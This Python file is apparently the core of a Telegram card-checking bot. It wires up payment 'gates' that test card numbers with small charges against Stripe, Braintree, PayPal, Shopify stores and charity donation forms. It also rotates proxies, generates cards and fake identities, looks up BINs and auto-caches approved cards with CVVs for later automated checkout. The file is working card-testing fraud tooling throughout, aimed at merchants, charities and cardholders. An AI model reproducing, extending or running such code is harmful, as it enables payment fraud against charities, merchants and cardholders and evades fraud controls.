import re
import requests
import json
import random
import time
import os
import sys
import signal
import asyncio
import telegram
import httpx
from user_agent import generate_user_agent
from faker import Faker
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
from config import BOT_TOKEN, PROXY, GATEWAY_AMOUNTS, REQUEST_TIMEOUT, RETRY_ATTEMPTS, COLOR_RED, COLOR_GREEN, COLOR_GRAY, COLOR_ORANGE, COLOR_RESET
from response_formatter_v2 import (
    format_card_response_v2,
    format_approved_response_v2,
    format_mass_check_start,
    format_mass_check_progress,
    format_mass_summary_v2,
    ApprovalStatus,
    build_main_menu,
    build_single_card_menu,
    build_auth_gates_menu,
    build_charge_gates_menu,
    build_mass_check_menu,
    build_tools_menu,
    build_settings_menu,
    build_scanners_menu,
    build_paired_gates_menu,
)
from metrics_collector import record_metric, get_summary
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
# Use WORKING direct gates instead of broken site-scraping gates
from gates.stripe_direct_auth import check as stripe_check  # FIXED: was gates.stripe
from gates.woostripe import woostripe_check
from gates.woostripe_auth import woostripe_auth_check
from gates.woostripe_template import woostripe_charge_check
from gates.woostripe_browser import (
    woostripe_browser_auth_async,
    woostripe_browser_charge_1_async,
    woostripe_browser_charge_5_async
)
from gates.madystripe import madystripe_check
from gates.checkout import checkout_check
from gates.bt_direct_auth import check as braintree_check  # FIXED: was gates.braintree
from gates.stripe_direct_auth import check as stripe_auth_check  # FIXED: was gates.stripe_auth
from gates.paypal_charge import paypal_charge_check
from gates.paypal_donate import paypal_donate_check
from gates.stripe_20 import stripe_20_check
# Phase 1 New Gateways
from gates.stripe_auth_epicalarc import stripe_auth_epicalarc_check
from gates.shopify_nano import shopify_nano_check, shopify_check_from_file
from gates.charge_stripe_wrapper import charge1_check, charge2_check, charge4_check, charge5_check
# charge3_check removed (saintvinson gateway deleted)
from gates.api_gateways import (
    braintree_auth_api_check
)
from gates.stripe_direct_charge import check as stripe_charge_check  # FIXED: was gates.stripe_charge
from gates.stripe_charity import gateway_check as stripe_charity_check
from gates.bt_direct_auth import check as braintree_auth_check  # FIXED: was gates.braintree_auth
from gates.nmi_auth import nmi_auth_check
from gates.adyen_auth import adyen_auth_check
from gates.authorizenet_auth import authorizenet_auth_check
from gates.stripe_direct_auth import check as stripe_direct_check  # FIXED: was gates.stripe_direct
from gates.nmi_browser import nmi_browser_check_async as nmi_browser_check
from gates.adyen_browser import adyen_browser_check_async as adyen_browser_check
from gates.braintree_browser import braintree_browser_check
from gates.bt_direct_auth import check as braintree_laguna_check  # FIXED: was gates.braintree_laguna
from gates.checkout_auth import checkout_auth_check
from gates.lions_club import lions_club_check
from gates.pariyatti_auth import pariyatti_auth_check
from gates.bellalliance_charge import bellalliance_charge_check
from gates.adespresso_auth import adespresso_auth_check
from gates.amex_auth import amex_auth_check
# Scraped gates from 528 donation sites
from gates.aclu_charge import check as aclu_charge_check, check_cent as aclu_cent, check_fifty as aclu_fifty, check_dollar as aclu_dollar
from gates.habitat_charge import check as habitat_charge_check, check_cent as habitat_cent, check_fifty as habitat_fifty, check_dollar as habitat_dollar
from gates.kiva_charge import check as kiva_charge_check, check_cent as kiva_cent, check_fifty as kiva_fifty, check_dollar as kiva_dollar
from gates.archive_charge import check as archive_charge_check, check_cent as archive_cent, check_fifty as archive_fifty, check_dollar as archive_dollar
from gates.wwf_charge import check as wwf_charge_check, check_cent as wwf_cent, check_fifty as wwf_fifty, check_dollar as wwf_dollar
from gates.chop_charge import check as chop_charge_check, check_cent as chop_cent, check_fifty as chop_fifty, check_dollar as chop_dollar
from gates.pbs_charge import check as pbs_charge_check, check_cent as pbs_cent, check_fifty as pbs_fifty, check_dollar as pbs_dollar
from gates.bt_direct_auth import check as bt_multi_auth_check
from gates.stripe_direct_auth import check as stripe_multi_auth_check
# New merchant gates with real API calls and donation form submissions
from gates.stripe_merchant_charge import stripe_merchant_charge_check
from gates.stripe_merchant_auth import stripe_merchant_auth_check
from gates.stripe_verified import (
    foe_check, charitywater_check, donorschoose_check,
    newschools_check, ywca_check
)
from gates.vbv_lookup import lookup_vbv, format_vbv_response
from gates.mass_check import (
    mass_check_sync,
    mass_check_async,
    get_available_gates,
    get_gate_info,
    check_single_card
)
from tools.shopify_manager import (
    get_next_shopify_site,
    advanced_shopify_health,
    mark_store_working,
    mark_store_failure,
)
from tools.card_generator import generate_cards, lookup_bin, format_gen_response
from tools.fake_identity import generate_fake_identity, format_fake_response
from tools.shopify_db import (
    init_db, add_store, remove_store, list_stores, get_store_with_products,
    get_random_store_with_product, count_stores, get_stores_to_scan, add_stores_bulk,
    add_stores_bulk_async, list_stores_full,
    cache_card, get_all_cached_cards, remove_cached_card, mark_card_declined, count_cached_cards
)
from gates.auto_checkout import auto_checkout_all_cards, extract_stripe_pk
from gates.autostripe import autostripe_check
from gates.card_cache import get_card_hash, get_cached_result, cache_result, classify_result


async def auto_cache_approved_card(card_num: str, card_mon: str, card_yer: str, card_cvv: str,
                                    gate_name: str, bank_name: str = None, country: str = None) -> str:
    """
    Auto-cache an approved card and return a status message for the response.
    Returns empty string if caching fails or is disabled.
    """
    try:
        success, msg, card_id = await asyncio.to_thread(
            cache_card, card_num, card_mon, card_yer, card_cvv,
            gate_name, None, bank_name, None, country
        )
        if success:
            return "\n💾 <i>Cached for Auto Checkout</i>"
        return ""
    except Exception as e:
        print(f"[Cache] Failed to cache card: {e}")
        return ""


async def format_and_cache_response(
    gateway_name: str,
    card_input: str,
    status: ApprovalStatus,
    message: str = "No response",
    elapsed_sec: float = 0.0,
    security_type: str = "Unknown",
    vbv_status: str = "Failed",
    proxy_alive: bool = True,
    bank_name: str = "Unknown",
    country: str = "Unknown",
    amount_usd: float = 0.01
) -> str:
    """
    Centralized async wrapper that formats the response AND auto-caches approved cards.
    All gateway handlers should use this instead of format_card_response_v2 directly.
    """
    formatted = format_card_response_v2(
        gateway_name=gateway_name,
        card_input=card_input,
        status=status,
        message=message,
        elapsed_sec=elapsed_sec,
        security_type=security_type,
        vbv_status=vbv_status,
        proxy_alive=proxy_alive,
        bank_name=bank_name,
        country=country,
        amount_usd=amount_usd
    )
    
    if status == ApprovalStatus.APPROVED:
        parts = card_input.split('|')
        if len(parts) >= 4:
            card_num, card_mon, card_yer, card_cvv = parts[0], parts[1], parts[2], parts[3]
            cache_msg = await auto_cache_approved_card(
                card_num, card_mon, card_yer, card_cvv, 
                gateway_name, bank_name, country
            )
            formatted += cache_msg
    
    return formatted
from tools.shopify_discovery import discover_store_products, scan_store, scan_pending_stores, scan_all_pending_stores
from gates.shopify_auto import shopify_auto_check

# Disable SSL warnings for proxy
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Colors for console output (now imported from config)
Z = COLOR_RED
F = COLOR_GREEN
GRAY = COLOR_GRAY
ORANGE = COLOR_ORANGE
RESET = COLOR_RESET

# Global proxy status
proxy_status = {"live": False, "checked": False}

# Global storage for uploaded files
uploaded_files = {}

# Store last document per user
last_document = {}

# Store ongoing mass checks - keyed by user_id and check_number
# Format: {user_id: {check_num: {"active": bool, "stop": bool, "message": message_obj}}}
ongoing_checks = {}
stop_requested = {}

# Background tasks for store operations (non-blocking)
# Format: {user_id: {"task": asyncio.Task, "type": str, "started": float}}
background_store_tasks = {}

# Global check number counter per user
check_numbers = {}  # {user_id: next_number}

# Store status messages for each check - enables tracking multiple concurrent mass checks
check_status = {}  # {f"{user_id}_{check_num}": message_obj}

# Concurrency limiter for mass checks - allows multiple mass checks simultaneously
mass_check_semaphore = asyncio.Semaphore(10)  # Max 10 concurrent card checks per file

# Support for concurrent file checks across multiple gateways
# Format: {f"{user_id}_{check_num}": {"approved": 0, "failed": 0, "status_msg": message_obj, "cards_processed": 0}}
concurrent_file_stats = {}
file_check_semaphore = asyncio.Semaphore(10)  # Max 10 concurrent file checks (allows running Braintree + Stripe etc simultaneously)

# ============================================================================
# PROXY POOL - Multiple proxies with automatic failover
# ============================================================================
proxy_pool = {
    "proxies": [],  # List of proxy URLs
    "current_index": 0,
    "failed_proxies": set(),  # Track temporarily failed proxies
    "last_rotation": 0
}

def init_proxy_pool():
    """Initialize proxy pool from environment variables"""
    import os
    proxies = []
    
    # Add main proxy
    main_proxy = os.environ.get('PROXY_HTTP') or os.environ.get('PROXY_HTTPS')
    if main_proxy:
        proxies.append(main_proxy)
    
    # Add residential proxy
    residential = os.environ.get('RESIDENTIAL_PROXY')
    if residential:
        proxies.append(residential)
    
    # Add additional proxies (PROXY_1, PROXY_2, etc.)
    for i in range(1, 6):
        proxy = os.environ.get(f'PROXY_{i}')
        if proxy:
            proxies.append(proxy)
    
    proxy_pool["proxies"] = list(set(proxies))  # Remove duplicates
    print(f"[*] Proxy pool initialized with {len(proxy_pool['proxies'])} proxies")

def get_next_proxy_from_pool():
    """Get next proxy from pool with rotation and failover"""
    if not proxy_pool["proxies"]:
        return PROXY
    
    available = [p for p in proxy_pool["proxies"] if p not in proxy_pool["failed_proxies"]]
    if not available:
        # Reset failed proxies if all are marked failed
        proxy_pool["failed_proxies"].clear()
        available = proxy_pool["proxies"]
    
    if not available:
        return PROXY
    
    # Round-robin rotation
    idx = proxy_pool["current_index"] % len(available)
    proxy_pool["current_index"] += 1
    
    proxy_url = available[idx]
    return {'http': proxy_url, 'https': proxy_url}

def mark_proxy_failed_in_pool(proxy_url):
    """Mark a proxy as temporarily failed"""
    if proxy_url:
        proxy_pool["failed_proxies"].add(proxy_url)

# ============================================================================
# CARD FORMAT AUTO-DETECTION & NORMALIZATION
# ============================================================================
import re

def normalize_card_input(raw_input: str) -> list:
    """
    Normalize card input from various formats to standard CARD|MM|YY|CVV format.
    Returns list of normalized cards.
    
    Supported formats:
    - 4111111111111111|05|26|123 (standard)
    - 4111111111111111|05|2026|123 (4-digit year)
    - 4111 1111 1111 1111 05/26 123 (spaces and slashes)
    - 4111-1111-1111-1111/05/26/123 (dashes and slashes)
    - 4111111111111111 05 26 123 (space-separated)
    - 4111111111111111,05,26,123 (comma-separated)
    """
    cards = []
    lines = raw_input.strip().split('\n')
    
    for line in lines:
        line = line.strip()
        if not line:
            continue
        
        # Already in correct format
        if '|' in line:
            parts = line.split('|')
            if len(parts) >= 4:
                card_num = re.sub(r'\D', '', parts[0])
                if len(card_num) >= 13:
                    mon = parts[1].strip().zfill(2)
                    year = parts[2].strip()
                    year = year[-2:] if len(year) == 4 else year.zfill(2)
                    cvv = parts[3].strip()
                    cards.append(f"{card_num}|{mon}|{year}|{cvv}")
            continue
        
        # Remove common separators and try to parse
        # Replace common delimiters with spaces
        normalized = re.sub(r'[-/,;:]', ' ', line)
        # Remove extra spaces
        normalized = re.sub(r'\s+', ' ', normalized).strip()
        
        # Try to extract card number (13-19 digits)
        card_match = re.search(r'(\d[\d\s]{12,22}\d)', normalized)
        if card_match:
            card_num = re.sub(r'\D', '', card_match.group(1))
            remaining = normalized[card_match.end():].strip()
            
            # Extract remaining numbers (month, year, cvv)
            numbers = re.findall(r'\d+', remaining)
            
            if len(numbers) >= 3 and len(card_num) >= 13:
                mon = numbers[0].zfill(2)[-2:]
                year = numbers[1][-2:] if len(numbers[1]) >= 2 else numbers[1].zfill(2)
                cvv = numbers[2]
                
                # Validate
                if 1 <= int(mon) <= 12 and len(cvv) >= 3:
                    cards.append(f"{card_num}|{mon}|{year}|{cvv}")
    
    return cards

# ============================================================================
# COUNTRY FLAGS
# ============================================================================
COUNTRY_FLAGS = {
    "United States": "🇺🇸", "USA": "🇺🇸", "US": "🇺🇸",
    "United Kingdom": "🇬🇧", "UK": "🇬🇧", "GB": "🇬🇧",
    "Canada": "🇨🇦", "CA": "🇨🇦",
    "Australia": "🇦🇺", "AU": "🇦🇺",
    "Germany": "🇩🇪", "DE": "🇩🇪",
    "France": "🇫🇷", "FR": "🇫🇷",
    "Spain": "🇪🇸", "ES": "🇪🇸",
    "Italy": "🇮🇹", "IT": "🇮🇹",
    "Netherlands": "🇳🇱", "NL": "🇳🇱",
    "Brazil": "🇧🇷", "BR": "🇧🇷",
    "Mexico": "🇲🇽", "MX": "🇲🇽",
    "India": "🇮🇳", "IN": "🇮🇳",
    "China": "🇨🇳", "CN": "🇨🇳",
    "Japan": "🇯🇵", "JP": "🇯🇵",
    "South Korea": "🇰🇷", "KR": "🇰🇷",
    "Russia": "🇷🇺", "RU": "🇷🇺",
    "Poland": "🇵🇱", "PL": "🇵🇱",
    "Turkey": "🇹🇷", "TR": "🇹🇷",
    "Nigeria": "🇳🇬", "NG": "🇳🇬",
    "South Africa": "🇿🇦", "ZA": "🇿🇦",
    "Argentina": "🇦🇷", "AR": "🇦🇷",
    "Colombia": "🇨🇴", "CO": "🇨🇴",
    "Chile": "🇨🇱", "CL": "🇨🇱",
    "Indonesia": "🇮🇩", "ID": "🇮🇩",
    "Philippines": "🇵🇭", "PH": "🇵🇭",
    "Thailand": "🇹🇭", "TH": "🇹🇭",
    "Vietnam": "🇻🇳", "VN": "🇻🇳",
    "Malaysia": "🇲🇾", "MY": "🇲🇾",
    "Singapore": "🇸🇬", "SG": "🇸🇬",
    "UAE": "🇦🇪", "United Arab Emirates": "🇦🇪",
    "Saudi Arabia": "🇸🇦", "SA": "🇸🇦",
    "Israel": "🇮🇱", "IL": "🇮🇱",
    "Sweden": "🇸🇪", "SE": "🇸🇪",
    "Norway": "🇳🇴", "NO": "🇳🇴",
    "Denmark": "🇩🇰", "DK": "🇩🇰",
    "Finland": "🇫🇮", "FI": "🇫🇮",
    "Switzerland": "🇨🇭", "CH": "🇨🇭",
    "Austria": "🇦🇹", "AT": "🇦🇹",
    "Belgium": "🇧🇪", "BE": "🇧🇪",
    "Portugal": "🇵🇹", "PT": "🇵🇹",
    "Ireland": "🇮🇪", "IE": "🇮🇪",
    "New Zealand": "🇳🇿", "NZ": "🇳🇿",
    "Greece": "🇬🇷", "GR": "🇬🇷",
}

def get_country_flag(country: str) -> str:
    """Get flag emoji for country"""
    if not country or country == "Unknown":
        return "🌍"
    return COUNTRY_FLAGS.get(country, COUNTRY_FLAGS.get(country.upper(), "🌍"))

def check_proxy():
    """Check if proxy is working with auto-reconnection support"""
    global proxy_status
    from gates.utilities import check_proxy_health, get_proxy, mark_proxy_success, mark_proxy_failure
    
    # Get proxy with auto-reconnection
    proxy_dict = get_proxy(force_check=True)
    
    # Check health
    is_alive, ip = check_proxy_health(proxy_dict, timeout=10)
    
    if is_alive:
        mark_proxy_success()
        proxy_status["live"] = True
        proxy_status["checked"] = True
        proxy_status["ip"] = ip
        print(f"{F}[✓] Proxy is LIVE - IP: {ip}{RESET}")
        return True
    else:
        # Try reconnection (wait and retry)
        print(f"{ORANGE}[!] Proxy not responding, attempting reconnection...{RESET}")
        time.sleep(2)
        is_alive, ip = check_proxy_health(proxy_dict, timeout=10)
        
        if is_alive:
            mark_proxy_success()
            proxy_status["live"] = True
            proxy_status["checked"] = True
            proxy_status["ip"] = ip
            print(f"{F}[✓] Proxy reconnected - IP: {ip}{RESET}")
            return True
        else:
            mark_proxy_failure()
            proxy_status["live"] = False
            proxy_status["checked"] = True
            print(f"{Z}[✗] Proxy is DEAD - Reconnection failed{RESET}")
            return False

def check_all_proxies_on_startup():
    """Test all proxies in pool at startup and show detailed results"""
    from gates.utilities import check_proxy_health
    import concurrent.futures
    
    proxies = proxy_pool["proxies"]
    if not proxies:
        print(f"{ORANGE}[!] No proxies configured{RESET}")
        return
    
    print(f"{F}[*] Testing {len(proxies)} proxies...{RESET}")
    
    results = []
    
    def test_proxy(proxy_url):
        """Test a single proxy and return result"""
        try:
            # Show full proxy URL (private tool)
            display = proxy_url.replace('http://', '').replace('https://', '')
            
            proxy_dict = {'http': proxy_url, 'https': proxy_url}
            is_alive, ip = check_proxy_health(proxy_dict, timeout=8)
            return (proxy_url, display, is_alive, ip)
        except Exception as e:
            return (proxy_url, proxy_url, False, str(e))
    
    # Test proxies in parallel (max 3 concurrent)
    with concurrent.futures.ThreadPoolExecutor(max_workers=3) as executor:
        futures = {executor.submit(test_proxy, p): p for p in proxies}
        for future in concurrent.futures.as_completed(futures):
            results.append(future.result())
    
    # Display results
    live_count = 0
    dead_count = 0
    live_proxies = []
    
    print(f"\n{'─' * 50}")
    print(f"{'PROXY STATUS':^50}")
    print(f"{'─' * 50}")
    
    for proxy_url, masked, is_alive, ip in results:
        if is_alive:
            live_count += 1
            live_proxies.append(proxy_url)
            print(f"{F}  ✓ {masked:<25} → {ip}{RESET}")
        else:
            dead_count += 1
            proxy_pool["failed_proxies"].add(proxy_url)
            print(f"{Z}  ✗ {masked:<25} → DEAD{RESET}")
    
    print(f"{'─' * 50}")
    
    # Summary
    if live_count > 0:
        print(f"{F}[✓] {live_count}/{len(proxies)} proxies LIVE{RESET}")
        proxy_status["live"] = True
        proxy_status["checked"] = True
        if live_proxies:
            # Set first live proxy IP as status
            for proxy_url, masked, is_alive, ip in results:
                if is_alive:
                    proxy_status["ip"] = ip
                    break
    else:
        print(f"{Z}[✗] All proxies DEAD - requests will fail{RESET}")
        proxy_status["live"] = False
        proxy_status["checked"] = True
    
    print()

def get_proxy_status_emoji():
    """Return emoji based on proxy status"""
    if not proxy_status["checked"]:
        return "⚪ Proxy: Not Checked"
    return "🟢 Proxy: Live" if proxy_status["live"] else "🔴 Proxy: Dead"

def get_next_check_number(user_id: int) -> int:
    """Get next check number for user"""
    if user_id not in check_numbers:
        check_numbers[user_id] = 1
    else:
        check_numbers[user_id] += 1
    return check_numbers[user_id]

# ============================================================================
# Gateway Information & Formatting
# ============================================================================

GATE_INFO = {
    # Auth Gates
    'stripe_auth': {
        'name': 'Stripe Auth',
        'cmd': '/sa',
        'amount': GATEWAY_AMOUNTS.get('stripe_auth', 0.00),
        'desc': 'Stripe authentication',
        'type': 'auth'
    },
    'braintree_auth': {
        'name': 'Braintree Auth',
        'cmd': '/mbt',
        'amount': GATEWAY_AMOUNTS.get('braintree_auth', 0.00),
        'desc': 'Braintree authentication',
        'type': 'auth'
    },
    'nmi_auth': {
        'name': 'NMI Auth',
        'cmd': '/nmi',
        'amount': GATEWAY_AMOUNTS.get('nmi_auth', 0.00),
        'desc': 'NMI payment gateway',
        'type': 'auth'
    },
    'adyen_auth': {
        'name': 'Adyen Auth',
        'cmd': '/adyen',
        'amount': GATEWAY_AMOUNTS.get('adyen_auth', 0.00),
        'desc': 'Adyen payment gateway',
        'type': 'auth'
    },
    'authorizenet_auth': {
        'name': 'Authorize.Net Auth',
        'cmd': '/authnet',
        'amount': GATEWAY_AMOUNTS.get('authorizenet_auth', 0.00),
        'desc': 'Authorize.Net gateway',
        'type': 'auth'
    },
    'stripe_direct': {
        'name': 'Stripe Direct',
        'cmd': '/sd',
        'amount': GATEWAY_AMOUNTS.get('stripe_direct', 0.00),
        'desc': 'Direct Stripe token check',
        'type': 'auth'
    },
    'nmi_browser': {
        'name': 'NMI Browser',
        'cmd': '/nmib',
        'amount': GATEWAY_AMOUNTS.get('nmi_browser', 0.00),
        'desc': 'NMI via Playwright browser',
        'type': 'auth'
    },
    'adyen_browser': {
        'name': 'Adyen Browser',
        'cmd': '/adyenb',
        'amount': GATEWAY_AMOUNTS.get('adyen_browser', 0.00),
        'desc': 'Adyen via Playwright browser',
        'type': 'auth'
    },
    'braintree_browser': {
        'name': 'Braintree Browser',
        'cmd': '/btb',
        'amount': GATEWAY_AMOUNTS.get('braintree_browser', 0.00),
        'desc': 'Braintree via Playwright browser',
        'type': 'auth'
    },
    'paypal_auth': {
        'name': 'PayPal Auth',
        'cmd': '/pp',
        'amount': GATEWAY_AMOUNTS.get('paypal_auth', 0.00),
        'desc': 'PayPal authentication',
        'type': 'auth'
    },
    'woostripe_auth': {
        'name': 'WooStripe Auth',
        'cmd': '/wsa',
        'amount': GATEWAY_AMOUNTS.get('woostripe_auth', 0.00),
        'desc': 'WooCommerce 3D Secure',
        'type': 'auth'
    },
    # Charge Gates
    'charge1': {
        'name': 'Charge 1',
        'cmd': '/c1',
        'amount': GATEWAY_AMOUNTS.get('stripe', 8.00),
        'desc': 'Standard charge processor',
        'type': 'charge'
    },
    'charge2': {
        'name': 'Charge 2',
        'cmd': '/c2',
        'amount': GATEWAY_AMOUNTS.get('stripe_20', 14.00),
        'desc': 'Standard charge processor',
        'type': 'charge'
    },
    'charge3': {
        'name': 'Charge 3',
        'cmd': '/c3',
        'amount': GATEWAY_AMOUNTS.get('saintvinson_givewp', 0.25),
        'desc': 'Standard charge processor',
        'type': 'charge'
    },
    'charge4': {
        'name': 'Charge 4',
        'cmd': '/c4',
        'amount': GATEWAY_AMOUNTS.get('stripe_js', 25.00),
        'desc': 'Standard charge processor',
        'type': 'charge'
    },
    'charge5': {
        'name': 'Charge 5',
        'cmd': '/c5',
        'amount': GATEWAY_AMOUNTS.get('stripe_payment_intent', 8.00),
        'desc': 'Standard charge processor',
        'type': 'charge'
    },
    'woostripe_charge': {
        'name': 'WooStripe Charge',
        'cmd': '/wsc',
        'amount': GATEWAY_AMOUNTS.get('woostripe_charge', 18.00),
        'desc': 'WooCommerce + Stripe',
        'type': 'charge'
    },
    'paypal_charge': {
        'name': 'PayPal Charge',
        'cmd': '/ppc',
        'amount': GATEWAY_AMOUNTS.get('paypal_charge', 5.00),
        'desc': 'PayPal direct charging',
        'type': 'charge'
    },
    'checkout': {
        'name': 'Checkout',
        'cmd': '/co',
        'amount': GATEWAY_AMOUNTS.get('checkout', 4.00),
        'desc': 'Checkout.com processor',
        'type': 'charge'
    },
    'madystripe': {
        'name': 'MadyStripe',
        'cmd': '/ms',
        'amount': GATEWAY_AMOUNTS.get('madystripe', 7.00),
        'desc': 'Custom Stripe variant',
        'type': 'charge'
    },
}

def get_gate_display(gate_key: str) -> str:
    """Format a gate for display with amount"""
    info = GATE_INFO.get(gate_key, {})
    name = info.get('name', gate_key)
    cmd = info.get('cmd', '')
    amount = info.get('amount', 0)
    return f"{name} ({cmd}) - ${amount:.2f}"

def get_gateway_amount(gateway_name: str) -> float:
    """Get the USD amount for a gateway by name"""
    gateway_map = {
        'paypal': GATEWAY_AMOUNTS.get('paypal_charge', 5.00),
        'paypal_charge': GATEWAY_AMOUNTS.get('paypal_charge', 5.00),
        'stripe_20': GATEWAY_AMOUNTS.get('stripe_20', 14.00),
        'stripe': GATEWAY_AMOUNTS.get('stripe', 8.00),
        'shopify': GATEWAY_AMOUNTS.get('shopify_nano', 0.01),
        'braintree': GATEWAY_AMOUNTS.get('braintree', 1.00),
        'blemart': GATEWAY_AMOUNTS.get('blemart', 0.01),
        'districtpeople': GATEWAY_AMOUNTS.get('districtpeople', 0.99),
        'saintvinson_givewp': GATEWAY_AMOUNTS.get('saintvinson_givewp', 0.25),
        'bgddesigns': GATEWAY_AMOUNTS.get('bgddesigns', 1.99),
        'staleks_florida': GATEWAY_AMOUNTS.get('staleks_florida', 5.99),
        'ccfoundation': GATEWAY_AMOUNTS.get('ccfoundation', 1.00),
        'madystripe': GATEWAY_AMOUNTS.get('madystripe', 7.00),
        'checkout': GATEWAY_AMOUNTS.get('checkout', 4.00),
        'woostripe': GATEWAY_AMOUNTS.get('woostripe', 10.00),
        'woostripe_auth': GATEWAY_AMOUNTS.get('woostripe_auth', 2.99),
        'woostripe_charge': GATEWAY_AMOUNTS.get('woostripe_charge', 18.00),
        'stripe_auth': GATEWAY_AMOUNTS.get('stripe_auth', 0.00),
        'stripe_js': GATEWAY_AMOUNTS.get('stripe_js', 25.00),
        'stripe_payment_intent': GATEWAY_AMOUNTS.get('stripe_payment_intent', 8.00),
    }
    return gateway_map.get(gateway_name.lower(), 0.01)

def register_check(user_id: int, check_num: int):
    """Register a new ongoing check"""
    if user_id not in ongoing_checks:
        ongoing_checks[user_id] = {}
    ongoing_checks[user_id][check_num] = True
    
    if user_id not in stop_requested:
        stop_requested[user_id] = {}
    stop_requested[user_id][check_num] = False

def unregister_check(user_id: int, check_num: int):
    """Unregister a check"""
    if user_id in ongoing_checks and check_num in ongoing_checks[user_id]:
        del ongoing_checks[user_id][check_num]
    if user_id in stop_requested and check_num in stop_requested[user_id]:
        del stop_requested[user_id][check_num]

def is_check_active(user_id: int, check_num: int) -> bool:
    """Check if a specific check is active"""
    return user_id in ongoing_checks and ongoing_checks[user_id].get(check_num, False)

def request_stop(user_id: int, check_num: int):
    """Request stop for a specific check"""
    if user_id in stop_requested:
        stop_requested[user_id][check_num] = True

def should_stop(user_id: int, check_num: int) -> bool:
    """Check if stop was requested for a specific check"""
    return user_id in stop_requested and stop_requested[user_id].get(check_num, False)

# ============================================================================
# Server-Side Error Logging (Not Posted in Responses)
# ============================================================================

def log_gateway_error(gateway_name: str, card_bin: str, error_type: str, error_msg: str, user_id: int = None, elapsed_ms: int = None):
    """
    Log gateway errors to server log file.
    Used internally for debugging and metrics - NOT sent to users.
    
    error_type: 'timeout', 'network', 'auth', 'declined', 'invalid', etc.
    """
    from datetime import datetime
    
    log_path = "logs/gateway_errors.log"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    log_entry = f"[{timestamp}] Gateway: {gateway_name} | BIN: {card_bin} | Type: {error_type} | Msg: {error_msg[:100]}"
    if user_id:
        log_entry += f" | User: {user_id}"
    if elapsed_ms:
        log_entry += f" | Time: {elapsed_ms}ms"
    log_entry += "\n"
    
    try:
        os.makedirs("logs", exist_ok=True)
        with open(log_path, 'a', encoding='utf-8') as f:
            f.write(log_entry)
    except Exception as e:
        print(f"{Z}[!] Failed to log gateway error: {e}{RESET}")


def log_error_metric(gateway_name: str, error_type: str, card_bin: str = None):
    """Log error metrics for aggregation and analysis"""
    from datetime import datetime
    
    log_path = "logs/error_metrics.log"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    metric = {
        'timestamp': timestamp,
        'gateway': gateway_name,
        'error_type': error_type,
        'card_bin': card_bin or 'unknown'
    }
    
    try:
        os.makedirs("logs", exist_ok=True)
        with open(log_path, 'a', encoding='utf-8') as f:
            f.write(json.dumps(metric) + "\n")
    except Exception as e:
        print(f"{Z}[!] Failed to log error metric: {e}{RESET}")

def lookup_bin_info(bin_number: str, extended=False) -> tuple:
    """
    Lookup BIN information using drlab API with fallback to antipublic.
    Returns (bank_name, country) tuple, or extended info dict if extended=True.
    Falls back to antipublic API if drlab fails, then to "Unknown".
    
    Extended info includes: bank, country, card_type, card_level, prepaid, brand, flag
    """
    if not bin_number or len(bin_number) < 6:
        if extended:
            return {"bank": "Unknown", "country": "Unknown", "card_type": "Unknown", 
                    "card_level": "", "prepaid": False, "brand": "Unknown", "flag": "🌍"}
        return "Unknown", "Unknown"
    
    bin_6 = bin_number[:6]
    extended_info = {
        "bank": "Unknown",
        "country": "Unknown", 
        "card_type": "Unknown",
        "card_level": "",
        "prepaid": False,
        "brand": "Unknown",
        "flag": "🌍"
    }
    
    # Try drlab API first
    try:
        url = f"https://drlabapis.onrender.com/api/ccgenerator?bin={bin_6}&count=1"
        response = requests.get(url, timeout=5)
        
        if response.status_code == 200:
            data = response.json()
            
            if isinstance(data, dict):
                extended_info["bank"] = data.get("bank", "Unknown")
                extended_info["country"] = data.get("country", "Unknown")
                extended_info["brand"] = data.get("brand", data.get("scheme", "Unknown"))
                extended_info["card_type"] = data.get("type", "Unknown")
                extended_info["card_level"] = data.get("level", data.get("card_level", ""))
                extended_info["prepaid"] = data.get("prepaid", False)
            elif isinstance(data, list) and len(data) > 0:
                first_item = data[0]
                if isinstance(first_item, dict):
                    extended_info["bank"] = first_item.get("bank", "Unknown")
                    extended_info["country"] = first_item.get("country", "Unknown")
                    extended_info["brand"] = first_item.get("brand", first_item.get("scheme", "Unknown"))
                    extended_info["card_type"] = first_item.get("type", "Unknown")
                    extended_info["card_level"] = first_item.get("level", first_item.get("card_level", ""))
                    extended_info["prepaid"] = first_item.get("prepaid", False)
            
            if extended_info["bank"] != "Unknown" or extended_info["country"] != "Unknown":
                extended_info["flag"] = get_country_flag(extended_info["country"])
                if extended:
                    return extended_info
                return extended_info["bank"], extended_info["country"]
    except (requests.RequestException, ValueError, KeyError) as e:
        pass
    
    # Fallback to antipublic API
    try:
        url = f"https://bins.antipublic.cc/bins/{bin_6}"
        response = requests.get(url, timeout=5)
        
        if response.status_code == 200:
            data = response.json()
            extended_info["bank"] = data.get("bank", "Unknown")
            extended_info["country"] = data.get("country_name", data.get("country", "Unknown"))
            extended_info["brand"] = data.get("brand", data.get("scheme", "Unknown"))
            extended_info["card_type"] = data.get("type", "CREDIT")
            extended_info["card_level"] = data.get("level", "")
            extended_info["prepaid"] = str(data.get("prepaid", "")).lower() in ["true", "yes", "1"]
            
            if extended_info["bank"] != "Unknown" or extended_info["country"] != "Unknown":
                extended_info["flag"] = get_country_flag(extended_info["country"])
                if extended:
                    return extended_info
                return extended_info["bank"], extended_info["country"]
    except (requests.RequestException, ValueError) as e:
        pass
    
    if extended:
        return extended_info
    return "Unknown", "Unknown"


def format_bin_info_extended(bin_number: str) -> str:
    """Format extended BIN info for display in responses"""
    info = lookup_bin_info(bin_number, extended=True)
    
    parts = []
    if info["flag"] != "🌍":
        parts.append(info["flag"])
    if info["country"] != "Unknown":
        parts.append(info["country"])
    if info["brand"] != "Unknown":
        parts.append(info["brand"].upper())
    if info["card_level"]:
        parts.append(info["card_level"])
    if info["prepaid"]:
        parts.append("PREPAID")
    
    return " | ".join(parts) if parts else "Unknown"

def detect_security_type(result: str) -> str:
    """
    Detect security type from gateway response.
    Returns: "2D", "3D", or "3DS"
    """
    if not result:
        return "2D"
    
    result_lower = result.lower()
    
    # 3DS (3D Secure 2) indicators
    if any(keyword in result_lower for keyword in ["3ds", "3d-secure", "3d secure 2", "acs", "challenge", "authenticate"]):
        return "3DS"
    
